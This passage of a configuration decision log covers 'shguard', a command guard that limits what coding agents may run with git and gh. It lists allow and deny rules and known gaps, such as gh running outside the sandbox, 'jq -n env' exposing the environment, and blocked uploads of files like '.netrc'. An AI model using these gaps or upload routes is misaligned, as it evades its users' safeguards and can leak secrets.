  (tsukasaI/shguard#1113); since 0.11 a target matches a basename at any
  depth.
- **gap (pending upstream)** rules carry no reason text, so the agent no
  longer reads "use fd" style guidance (tsukasaI/shguard#1112);
  `blocked-band.tsx` points a refused `find` at the Glob tool instead.
- **regression (pending upstream)** `bun`, `sed`, `awk` and other
  denylisted heads cannot get a row even from the user config, so agents
  cannot run `bun test` (tsukasaI/shguard#1111; `fd` got a row in 0.11, relative
  paths only and without `-x`); the other missing
  rows (`git log -5`, `git fetch`, `gh api`, `nix build`, ...) are
  tsukasaI/shguard#1115.
- **gap (permanent, user-owned)** `jq -n env` prints the environment; the
  `jq` row accepts it by decision.
- **gap (permanent)** a bare `git commit` is allowed and opens
  `core.editor`: a row cannot require `-m`.

The 0.9 cases in `tests/shguard-parity-check.sh` were kept, with 0.10
expectations: 47 flipped (46 allow->deny because the command has no row,
and `cat foo/.env.local` deny->allow, the basename gap above).

## 28. git/gh write rows: block only what loses work for good, 2026-11-01

Owner decision: agents run commit, rebase, reset, push and gh PR work
themselves; shguard blocks only operations that reflog or GitHub cannot
undo. `config.toml` gains rows for `git add|commit|switch|reset|rebase|merge|cherry-pick|revert|stash|fetch|pull|worktree|tag|mv`
and `gh pr create|edit|comment|ready|close|reopen|checkout|merge`,
`gh issue create|comment|edit|close|reopen`, `gh label create`,
`gh run rerun|watch` and a GET-only `gh api`. A destructive option is
listed in its row and blocked by a named rule (`dotfiles-git-reset-discard-worktree`,
`-switch-discard`, `-worktree-remove-force`, `-tag-delete`,
`dotfiles-gh-pr-checkout-force`, `-pr-merge-admin`); `git checkout`,
`restore`, `clean`, `rm` get no row. Also allowed by decision: `gh pr merge`
(review-gate decides when) and `git stash drop|clear`.

Update 2026-12-15 (owner decision): the `gh pr checkout` row is removed.
gh runs outside the sandbox, so its checkout is not bound by denyWrite.
Checking out a branch is left to the user (`worktree-flow`:
`git worktree add`).

- **gap (pending upstream)** `git push --force-with-lease` stays refused
  although the owner wants it: the embedded `git-push-force-with-lease` is
  an Ask, and a user config can neither disable an embedded rule nor
  lift one Ask without `ask_outcome = "ask"` everywhere.
- **gap (permanent)** `git branch -d` stays refused: the embedded
  `["git","branch"]` row is listing-only and a second row with that key is
  a load error.
- **new rule** `dotfiles-gh-upload-path`: gh runs outside the sandbox, so
  a `--body-file` is limited to `/private/tmp`, `/tmp` and the repository
  by listing every other root entry (plus the `/.vol`, `/.resolve`,
  `/.nofollow`, `/.file` aliases). The parity case `--body-file
  /x/.netrc` became `/etc/x/.netrc`: a new root directory needs root.
- `git commit -F` stays unlisted (it reads any file into a message a push
  publishes); `git fetch|pull` from a URL or scp remote is blocked like
  push (`dotfiles-git-fetch-url-remote`, `-pull-url-remote`); `git mv`
  onto a protected ancestor is blocked like cp
  (`dotfiles-rename-protected-ancestor-git-mv`).

## 29. gh body files: scratchpad only, 2026-12-14

#28 also allowed body files from the repository, and a relative path passed.
The new rule `dotfiles-gh-body-file-scratchpad` limits `-F/--body-file` to
absolute paths: it lists one prefix target per first byte other than `/`
that the loader accepts (a rule cannot say "only under"; `.` takes
two-byte prefixes because a bare `.` prefix is rejected).
Absolute paths stay with `dotfiles-gh-upload-path`, now documented as
`/private/tmp/claude-501/...` only.

- A target also hits the operand, so digits are left out of the rule: they
  would refuse every PR and issue number in the six rows that take both
  (`gh pr edit`, `comment`, `merge`, `review`; `gh issue comment`, `edit`).
  Two rules add the digits for `gh pr create` and `gh issue create`.
- **cost** in those six rows a relative body file that starts with a digit
  still passes, and a branch name as the operand is refused with `-F`.
- URL operands stay refused in every row (owner, 2026-12-23): a URL can name
  a host other than GitHub.
- `--body-file -` is refused too. This supersedes #209 (owner, 2026-12-23).
